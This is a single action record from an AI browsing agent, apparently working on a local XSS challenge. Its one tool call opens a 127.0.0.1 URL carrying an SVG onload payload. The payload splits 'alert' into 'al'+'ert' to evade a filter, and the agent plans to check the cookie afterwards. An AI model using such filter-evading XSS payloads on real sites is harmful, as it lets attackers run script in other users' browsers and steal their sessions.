# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 改用setTimeout延迟alert使页面先加载完成

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 用setTimeout延迟alert让load事件先完成避免timeout, 导航后eval检查cookie和document.title确认XSS执行","directly_call_identifier":"navigate_payload_url_async_alert","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":20,"url":"http://127.0.0.1:32861/page?name=%3Csvg%20onload%3D%22setTimeout(function()%7Bwindow%5B%27al%27%2B%27ert%27%5D(%27XSS%27)%3B%7D%2C500)%22%3E"},"human_readable_thought":"改用setTimeout延迟alert使页面先加载完成","identifier":"navigate_payload_async_alert"}
```

